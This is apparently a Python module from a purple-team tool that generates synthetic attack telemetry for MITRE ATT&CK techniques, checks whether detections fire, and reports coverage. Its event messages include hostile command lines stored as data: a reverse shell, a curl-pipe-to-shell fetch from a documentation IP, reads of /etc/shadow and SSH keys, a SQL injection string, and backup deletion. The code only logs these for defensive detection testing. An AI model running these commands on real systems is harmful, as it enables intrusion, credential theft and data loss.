"""Purple-team validation: connect offense to defense with evidence.

* Safe synthetic adversary emulation (no real attack traffic) for a MITRE
  technique against an in-scope asset.
* Red-team finding -> auto-generated Sigma rule -> replay synthetic event ->
  verify the blue detection fired -> record coverage.
* Coverage matrix: MITRE technique x asset x detected/observed, backed by
  actual test evidence (a filled matrix is not proof of security unless it is
  backed by tests + evidence — which is exactly what is stored here).
"""
from __future__ import annotations

import json
import time

from ..detect.mitre import TECHNIQUES, normalize_technique, primary_technique
from ..detect.schema import canonical_event, event_dedupe_id

_SIM_ATTACKER = "203.0.113.250"
_SIM_C2 = "203.0.113.77"


def synthetic_events(technique: str, asset: str, *, ts: float | None = None,
                     source_id: str = "purple-sim") -> list[dict]:
    """Build safe, synthetic telemetry for a technique (never sends packets)."""
    t = normalize_technique(technique)
    base_t = t.split(".", 1)[0]
    now = float(ts if ts is not None else time.time())
    host = str(asset or "asset")

    def ev(i: int, **kw) -> dict:
        kw.setdefault("ts", now - 30 + i)
        kw.setdefault("host", host)
        kw.setdefault("asset", host)
        kw.setdefault("source_id", source_id)
        kw.setdefault("source_kind", "purple-sim")
        kw.setdefault("provenance", "purple-team-simulation")
        e = canonical_event(**kw)
        e["id"] = event_dedupe_id(source_id, e["ts"], f"{t}:{i}:{host}", host,
                                  e.get("user", ""), e.get("action", ""))
        return e

    events: list[dict] = []
    if t == "T1110" or base_t == "T1110":
        for i in range(6):
            events.append(ev(i, category="authentication", action="ssh_failed", outcome="failure",
                             severity="medium", user="root", src_ip=_SIM_ATTACKER,
                             dst_port=22, protocol="ssh", technique="T1110",
                             message="Failed password for root from 203.0.113.250 port 40000 ssh2",
                             raw_preview="simulated ssh failed login"))
    elif t == "T1078" or base_t == "T1078":
        for i in range(3):
            events.append(ev(i, category="authentication", action="ssh_failed", outcome="failure",
                             severity="medium", user="svc-backup", src_ip=_SIM_ATTACKER,
                             dst_port=22, protocol="ssh", technique="T1110",
                             message="Failed password for svc-backup", raw_preview="sim failed"))
        events.append(ev(4, category="authentication", action="ssh_accepted", outcome="success",
                         severity="medium", user="svc-backup", src_ip=_SIM_ATTACKER,
                         dst_port=22, protocol="ssh", technique="T1078",
                         message="Accepted password for svc-backup", raw_preview="sim accepted"))
    elif t in ("T1059", "T1059.004"):
        events.append(ev(0, category="process", action="execve", outcome="success",
                         severity="critical", user="www-data", process="bash",
                         technique="T1059.004",
                         message="bash -i >& /dev/tcp/203.0.113.250/4444 0>&1",
                         raw_preview="simulated reverse shell"))
    elif t == "T1003":
        events.append(ev(0, category="process", action="execve", outcome="success",
                         severity="high", user="root", process="cat", technique="T1003",
                         message="cat /etc/shadow", raw_preview="simulated credential dump"))
    elif t == "T1190":
        events.append(ev(0, category="web", action="http_request", outcome="success",
                         severity="high", technique="T1190",
                         message="GET /search?q=1' union select username,password from users--",
                         raw_preview="simulated web exploit payload",
                         metadata={"url": f"http://{host}/search", "method": "GET"}))
    elif t == "T1046":
        for i in range(12):
            events.append(ev(i, category="network", action="connection", outcome="success",
                             severity="info", src_ip=_SIM_ATTACKER, dst_ip=host,
                             dst_port=20 + i, protocol="tcp", technique="T1046",
                             message=f"connection attempt to port {20 + i}",
                             raw_preview="simulated port scan"))
    elif t == "T1071.004":
        for i in range(4):
            q = f"{'a1b2c3d4e5f6g7h8i9j0k1l2m3n4o5p6'}.tunnel.example"
            events.append(ev(i, category="dns", action="dns_query", outcome="success",
                             severity="info", technique="T1071.004", message=q,
                             raw_preview="simulated dns tunnel query",
                             metadata={"query": q, "qtype": "TXT"}))
    elif t == "T1071" or base_t == "T1071":
        events.append(ev(0, category="ids_alert", action="alert", outcome="detected",
                         severity="high", src_ip=host, dst_ip=_SIM_C2, dst_port=443,
                         protocol="tcp", technique="T1071",
                         message="C2 beacon command and control traffic detected",
                         raw_preview="simulated C2 beacon"))
        for i in range(5):
            events.append(ev(i + 1, category="network", action="connection", outcome="success",
                             severity="info", src_ip=host, dst_ip=_SIM_C2, dst_port=443,
                             protocol="tcp", technique="T1071",
                             message=f"beacon connection {i}", raw_preview="simulated beacon",
                             metadata={"bytes_toserver": 512}))
    elif t == "T1548":
        events.append(ev(0, category="authentication", action="ssh_accepted", outcome="success",
                         severity="medium", user="deploy", src_ip=_SIM_ATTACKER, dst_port=22,
                         technique="T1078", message="Accepted password for deploy",
                         raw_preview="sim accepted"))
        events.append(ev(5, category="authentication", action="sudo", outcome="success",
                         severity="medium", user="deploy", process="sudo", technique="T1548",
                         message="cat /etc/shadow", raw_preview="simulated sudo"))
    elif t == "T1136":
        events.append(ev(0, category="authentication", action="user_created", outcome="success",
                         severity="high", user="backdoor", process="useradd", technique="T1136",
                         message="new user: name=backdoor", raw_preview="simulated useradd"))
    elif t == "T1053.003":
        events.append(ev(0, category="process", action="cron", outcome="success",
                         severity="low", user="root", process="cron", technique="T1053.003",
                         message="curl http://203.0.113.250/x.sh | sh",
                         raw_preview="simulated cron persistence"))
    elif t == "T1021":
        events.append(ev(0, category="authentication", action="remote_login", outcome="success",
                         severity="high", user="svc-deploy", src_ip="10.0.0.9", dst_port=22,
                         protocol="ssh", technique="T1021",
                         message="Accepted publickey for svc-deploy from 10.0.0.9 port 22 ssh2",
                         raw_preview="simulated lateral remote service login"))
    elif t == "T1041":
        events.append(ev(0, category="network", action="data_transfer", outcome="success",
                         severity="high", src_ip=host, dst_ip=_SIM_C2, dst_port=443,
                         protocol="tcp", technique="T1041",
                         message="outbound transfer 12000000 bytes to 203.0.113.77:443",
                         raw_preview="simulated exfiltration over C2 channel",
                         metadata={"direction": "outbound", "bytes_out": 12000000,
                                   "bytes_toserver": 12000000}))
    elif t == "T1048":
        events.append(ev(0, category="network", action="alt_protocol_transfer", outcome="success",
                         severity="high", src_ip=host, dst_ip="203.0.113.88", dst_port=53,
                         protocol="dns", technique="T1048",
                         message="DNS TXT exfil transfer 2MB to 203.0.113.88",
                         raw_preview="simulated exfiltration over alternative protocol",
                         metadata={"bytes_out": 2000000}))
    elif t == "T1105":
        events.append(ev(0, category="process", action="execve", outcome="success",
                         severity="high", user="www-data", process="curl", technique="T1105",
                         message="curl -s http://203.0.113.250/tool.sh -o /tmp/tool.sh && chmod +x /tmp/tool.sh",
                         raw_preview="simulated ingress tool transfer"))
    elif t == "T1543":
        events.append(ev(0, category="process", action="service_modify", outcome="success",
                         severity="high", user="root", process="systemctl", technique="T1543",
                         message="Created /etc/systemd/system/updater.service ExecStart=/tmp/.hidden",
                         raw_preview="simulated systemd service persistence"))
    elif t == "T1547":
        events.append(ev(0, category="file", action="file_write", outcome="success",
                         severity="high", user="root", process="bash", technique="T1547",
                         message="echo '/tmp/.x &' >> /etc/rc.local",
                         raw_preview="simulated autostart persistence"))
    elif t == "T1098":
        events.append(ev(0, category="process", action="execve", outcome="success",
                         severity="high", user="root", process="usermod", technique="T1098",
                         message="usermod -aG sudo backdoor",
                         raw_preview="simulated account manipulation"))
    elif t == "T1552":
        events.append(ev(0, category="process", action="execve", outcome="success",
                         severity="high", user="www-data", process="cat", technique="T1552",
                         message="cat /root/.ssh/id_rsa",
                         raw_preview="simulated unsecured credential access"))
    elif t == "T1490":
        events.append(ev(0, category="process", action="execve", outcome="success",
                         severity="high", user="root", process="rm", technique="T1490",
                         message="rm -rf /var/backups/*",
                         raw_preview="simulated recovery inhibition"))
    elif t == "T1222":
        events.append(ev(0, category="process", action="execve", outcome="success",
                         severity="high", user="www-data", process="chmod", technique="T1222",
                         message="chmod 4755 /tmp/rootsh",
                         raw_preview="simulated permission modification"))
    elif t == "T1539":
        events.append(ev(0, category="process", action="execve", outcome="success",
                         severity="high", user="www-data", process="cp", technique="T1539",
                         message="cp ~/.mozilla/firefox/prod.default/cookies.sqlite /tmp/c",
                         raw_preview="simulated session cookie theft"))
    elif t == "T1087":
        events.append(ev(0, category="process", action="execve", outcome="success",
                         severity="high", user="www-data", process="getent", technique="T1087",
                         message="getent passwd | cut -d: -f1",
                         raw_preview="simulated account discovery"))
    elif t == "T1568.002":
        dga = "k8f3q9x2m7v1z6b4c0d5e2a9f7h1j.example"
        events.append(ev(0, category="dns", action="dns_query", outcome="success",
                         severity="medium", src_ip=host, dst_ip="203.0.113.91", dst_port=53,
                         protocol="dns", technique="T1568.002", message=dga,
                         raw_preview="simulated DGA DNS query",
                         metadata={"query": dga}))
    elif t == "T1486":
        events.append(ev(0, category="file", action="file_event", outcome="success",
                         severity="critical", process="/tmp/encryptor", technique="T1486",
                         message="/data/invoice.pdf.encrypted",
                         raw_preview="simulated ransomware extension"))
    elif t == "T1070":
        events.append(ev(0, category="process", action="execve", outcome="success",
                         severity="high", user="root", process="journalctl", technique="T1070",
                         message="journalctl --vacuum-time=1s",
                         raw_preview="simulated log tampering"))
    elif t == "T1562" or t == "T1078.004":
        events.append(ev(0, category="cloud", action="stoplogging", outcome="success",
                         severity="high", user="admin", technique="T1562",
                         message="StopLogging on cloudtrail: ok",
                         raw_preview="simulated cloud log tampering"))
    else:
        # Generic observable event for unmapped techniques: a signature rule
        # cannot exist yet, so coverage records the telemetry gap.
        events.append(ev(0, category="process", action="execve", outcome="success",
                         severity="low", process="unknown", technique=t or "",
                         message=f"simulated behavior for {t or 'unknown technique'}",
                         raw_preview=f"purple simulation for {t}"))
    return events


def _record_test(store, *, technique: str, asset: str, detected: bool, observed: bool,
                 alert_ids: list[str], detection_ids: list[str], rule_ids: list[str],
                 source: str, extra: dict | None = None) -> dict:
    body = {"technique": technique, "asset": asset, "detected": detected, "observed": observed,
            "alert_ids": alert_ids, "detection_ids": detection_ids, "rule_ids": rule_ids,
            "source": source, "simulated": True, "ts": time.time(), **(extra or {})}
    ev_id = store.add_evidence("", "purple_test", f"{technique}@{asset}", json.dumps(body, default=str))
    body["evidence_id"] = ev_id
    try:
        store.upsert_coverage_test(
            technique, asset, tested=True, detected=bool(detected),
            rule_id=str(rule_ids[0]) if rule_ids else "", evidence_id=ev_id)
    except Exception:
        pass
    try:
        root = store.upsert_asset(asset, "target", asset, {})
        test_asset = store.upsert_asset(asset, "purple_test", ev_id, body)
        store.add_asset_edge(asset, root, test_asset, "tested_with")
        if detected and alert_ids:
            a_asset = store.upsert_asset(asset, "alert", alert_ids[0], {"technique": technique})
            store.add_asset_edge(asset, test_asset, a_asset, "detected_as")
    except Exception:
        pass
    try:
        store.append_audit("purple_team", "simulation_completed", asset,
                           f"{technique}: detected={detected} observed={observed}",
                           ev_id, detail=body)
    except Exception:
        pass
    return body


def _matches(result: dict, technique: str, asset: str) -> tuple[bool, bool, list, list, list]:
    want = normalize_technique(technique)
    want_base = want.split(".", 1)[0]
    asset_l = str(asset or "").lower()

    def tech_match(t: str) -> bool:
        tt = normalize_technique(t)
        return bool(tt) and (tt == want or tt.split(".", 1)[0] == want_base)

    alert_ids, det_ids, rule_ids = [], [], []
    for a in result.get("alerts") or []:
        if str(a.get("asset") or "").lower() == asset_l and tech_match(a.get("mitre_technique") or ""):
            alert_ids.append(a.get("id"))
            if a.get("detection_id"):
                det_ids.append(a.get("detection_id"))
            for r in str(a.get("rule_id") or "").split(","):
                if r and r not in rule_ids:
                    rule_ids.append(r)
    observed = bool(alert_ids)
    for d in result.get("detections") or []:
        if str(d.get("asset") or "").lower() == asset_l and tech_match(d.get("mitre_technique") or ""):
            if d.get("id") not in det_ids:
                det_ids.append(d.get("id"))
            for r in str(d.get("rule_id") or "").split(","):
                if r and r not in rule_ids:
                    rule_ids.append(r)
            observed = True
    return bool(alert_ids), observed, alert_ids, det_ids, rule_ids


def simulate_attack(store, engine, *, technique: str, asset: str, ts: float | None = None,
                    events: list[dict] | None = None) -> dict:
    """Run a safe simulated technique and assert whether blue detection fired."""
    from ..detect.behaviors import BEHAVIOR_RULES_BY_ID, simulate_behavior
    if str(technique or "") in BEHAVIOR_RULES_BY_ID:
        return simulate_behavior(store, engine, str(technique), asset, ts=ts)
    t = normalize_technique(technique)
    if not t:
        raise ValueError("technique must be a MITRE ATT&CK ID (e.g. T1110)")
    if not engine.scope.is_in_scope(asset):
        store.append_audit("purple_team", "simulation_refused_out_of_scope", asset,
                           "out of scope, no action taken", detail={"technique": t})
        return {"ok": False, "out_of_scope": True, "technique": t, "asset": asset,
                "message": "out of scope, no action taken"}
    evs = events if events is not None else synthetic_events(t, asset, ts=ts)
    result = engine.ingest(evs, source_id="purple-sim")
    detected, observed, alert_ids, det_ids, rule_ids = _matches(result, t, asset)
    return _record_test(store, technique=t, asset=asset, detected=detected, observed=observed,
                        alert_ids=alert_ids, detection_ids=det_ids, rule_ids=rule_ids,
                        source="simulation")


def run_red_finding_scenario(store, engine, finding: dict, *, asset: str | None = None,
                             ts: float | None = None) -> dict:
    """Red finding -> auto Sigma rule -> simulated event -> verify detection fired."""
    asset = str(asset or finding.get("asset") or "")
    if not engine.scope.is_in_scope(asset):
        store.append_audit("purple_team", "scenario_refused_out_of_scope", asset,
                           "out of scope, no action taken")
        return {"ok": False, "out_of_scope": True, "asset": asset,
                "message": "out of scope, no action taken"}
    gen = engine.rule_from_finding(finding)
    pattern = (gen.get("patterns") or ["union select"])[0]
    now = float(ts if ts is not None else time.time())
    ev = canonical_event(ts=now, source_id="purple-scenario", source_kind="purple-sim",
                         provenance="red-finding-simulation", category="web",
                         action="http_request", outcome="success", severity="high",
                         host=asset, asset=asset, technique="T1190",
                         message=f"GET /?q={pattern}", raw_preview=f"simulated {pattern}")
    ev["id"] = event_dedupe_id("purple-scenario", now, str(pattern), asset)
    result = engine.ingest([ev], source_id="purple-scenario")
    detected, observed, alert_ids, det_ids, rule_ids = _matches(result, "T1190", asset)
    body = _record_test(store, technique="T1190", asset=asset, detected=detected,
                        observed=observed, alert_ids=alert_ids, detection_ids=det_ids,
                        rule_ids=list({gen.get("rule_id"), *rule_ids}),
                        source="red-finding-scenario",
                        extra={"finding_id": finding.get("finding_id") or finding.get("id"),
                               "generated_rule_id": gen.get("rule_id"),
                               "pattern": pattern})
    body.update({"ok": True, "rule_id": gen.get("rule_id"), "rule_text": gen.get("rule_text"),
                 "detected": detected, "observed": observed, "alert_ids": alert_ids,
                 "coverage_updated": True})
    return body


def coverage_matrix(store, engine=None) -> dict:
    """MITRE technique x asset coverage backed by stored purple-test evidence."""
    tests: list[dict] = []
    try:
        rows = store.conn.execute(
            "SELECT body FROM evidence WHERE kind='purple_test' ORDER BY created").fetchall()
        for r in rows:
            try:
                tests.append(json.loads(r[0] or "{}"))
            except Exception:
                continue
    except Exception:
        pass
    alerts = []
    try:
        alerts = store.list_alerts(limit=2000)
    except Exception:
        alerts = []
    rule_coverage = {}
    try:
        if engine is not None:
            rule_coverage = engine.coverage()
    except Exception:
        rule_coverage = {}
    covered_rules = set(rule_coverage.get("covered") or [])
    # Also derive rule coverage directly from stored rules if no engine.
    if not covered_rules:
        try:
            for rule in store.list_rules(enabled=True, limit=1000):
                t = normalize_technique(rule.get("mitre_technique") or "")
                if t:
                    covered_rules.add(t)
        except Exception:
            pass

    per_tech: dict[str, dict] = {}
    for t in TECHNIQUES:
        per_tech[t] = {"technique": t, "name": TECHNIQUES[t]["name"],
                       "tactic": TECHNIQUES[t]["tactic"], "has_rule": t in covered_rules,
                       "tested_assets": set(), "detected_assets": set(),
                       "observed_assets": set(), "tests": 0, "detected": 0}
    matrix_rows = []
    for test in tests:
        t = normalize_technique(test.get("technique") or "")
        asset = str(test.get("asset") or "")
        if not t:
            continue
        rec = per_tech.setdefault(t, {"technique": t, "name": t, "tactic": "",
                                      "has_rule": t in covered_rules, "tested_assets": set(),
                                      "detected_assets": set(), "observed_assets": set(),
                                      "tests": 0, "detected": 0})
        rec["tests"] += 1
        rec["tested_assets"].add(asset)
        if test.get("detected"):
            rec["detected"] += 1
            rec["detected_assets"].add(asset)
        if test.get("observed"):
            rec["observed_assets"].add(asset)
        matrix_rows.append({"technique": t, "asset": asset,
                            "detected": bool(test.get("detected")),
                            "observed": bool(test.get("observed")),
                            "alert_ids": test.get("alert_ids") or [],
                            "source": test.get("source", ""),
                            "evidence_id": test.get("evidence_id", "")})
    for a in alerts:
        t = normalize_technique(a.get("mitre_technique") or "")
        asset = str(a.get("asset") or "")
        if not t or not a.get("in_scope", True):
            continue
        rec = per_tech.setdefault(t, {"technique": t, "name": t, "tactic": "",
                                      "has_rule": t in covered_rules, "tested_assets": set(),
                                      "detected_assets": set(), "observed_assets": set(),
                                      "tests": 0, "detected": 0})
        rec["observed_assets"].add(asset)
    techniques = []
    for t, rec in sorted(per_tech.items()):
        if not (rec["tests"] or rec["has_rule"] or rec["observed_assets"]):
            continue
        techniques.append({
            "technique": t, "name": rec["name"], "tactic": rec["tactic"],
            "has_rule": rec["has_rule"], "tests": rec["tests"], "detected": rec["detected"],
            "tested_assets": sorted(rec["tested_assets"]),
            "detected_assets": sorted(rec["detected_assets"]),
            "observed_assets": sorted(rec["observed_assets"]),
            "gap": "no_detection_rule" if not rec["has_rule"] else (
                "rule_not_tested" if not rec["tests"] else (
                    "tested_not_detected" if rec["detected"] == 0 else "covered")),
        })
    tested = [r for r in techniques if r["tests"] > 0]
    detected = [r for r in tested if r["detected"] > 0]
    behavior_cov = {}
    try:
        from ..detect.behaviors import atlas_coverage
        behavior_cov = atlas_coverage(store)
    except Exception:
        behavior_cov = {}
    return {
        "techniques": techniques, "matrix": matrix_rows,
        "behavior": behavior_cov,
        "summary": {
            "catalog_techniques": len(TECHNIQUES),
            "with_rules": len(covered_rules),
            "tested_techniques": len(tested),
            "detected_techniques": len(detected),
            "purple_tests": len(tests),
            "gaps": [r["technique"] for r in techniques
                     if r["gap"] in ("no_detection_rule", "tested_not_detected")],
            "behavior_rules": int(behavior_cov.get("rules_total") or 0),
            "behavior_tested": int(behavior_cov.get("rules_tested") or 0),
            "behavior_detected": int(behavior_cov.get("rules_detected") or 0),
            "atlas_covered": int(behavior_cov.get("covered_count") or 0),
            "atlas_tested": int(behavior_cov.get("tested_count") or 0),
            "atlas_detected": int(behavior_cov.get("detected_count") or 0),
        },
    }


def defense_coverage_markdown(store, engine=None) -> str:
    cov = coverage_matrix(store, engine)
    s = cov["summary"]
    lines = ["# Defense Coverage (MITRE ATT&CK)", "",
             f"- Catalog techniques: {s['catalog_techniques']}",
             f"- Techniques with a detection rule: {s['with_rules']}",
             f"- Techniques tested by purple-team simulation: {s['tested_techniques']}",
             f"- Techniques with a verified detection: {s['detected_techniques']}",
             f"- Purple-team tests recorded: {s['purple_tests']}", "",
             "> Coverage is backed by stored purple-team test evidence (`evidence.kind = purple_test`), "
             "not by a filled-in matrix alone.", "",
             "| Technique | Name | Tactic | Rule | Tests | Detected | Tested assets | Status |",
             "|---|---|---|---|---|---|---|---|"]
    for r in cov["techniques"]:
        lines.append(f"| {r['technique']} | {r['name']} | {r['tactic']} | "
                     f"{'yes' if r['has_rule'] else 'no'} | {r['tests']} | {r['detected']} | "
                     f"{', '.join(r['tested_assets']) or '-'} | {r['gap']} |")
    lines.append("")
    b = cov.get("behavior") or {}
    if b:
        bs = b.get("rules") or []
        tested = sum(1 for r in bs if (r.get("purple") or {}).get("tested"))
        detected = sum(1 for r in bs if (r.get("purple") or {}).get("detected"))
        lines += ["## AI-Agent Behaviour Detection (AAD-adapted, MIT)", "",
                  f"- Behaviour rules: {len(bs)}; purple-simulated: {tested}; direct alert verified: {detected}",
                  f"- ATLAS techniques mapped: {b.get('covered_count', 0)}; purple-tested: {b.get('tested_count', 0)}; "
                  f"verified: {b.get('detected_count', 0)} (ATLAS {b.get('version', '')}; {b.get('license', '')})",
                  "- Weak base rules (`beh-agent-cloud-bedrock-enum`, `beh-agent-cloud-bedrock-invoke`) intentionally "
                  "stay below the single-signal alert threshold; their purple scenario records a detection record "
                  "and the correlation rule raises the alert.",
                  "", "| Rule | Title | ATT&CK | ATLAS | Severity | Purple tested | Alert verified | Upstream (MIT) |",
                  "|---|---|---|---|---|---|---|---|"]
        for r in bs:
            pu = r.get("purple") or {}
            lines.append(f"| {r['id']} | {r['title']} | {r['technique']} | "
                         f"{', '.join(r.get('atlas') or []) or '-'} | {r['severity']} | "
                         f"{'yes' if pu.get('tested') else 'no'} | {'yes' if pu.get('detected') else 'no'} | "
                         f"{r.get('source', '')} |")
        lines.append("")
    return "\n".join(lines)
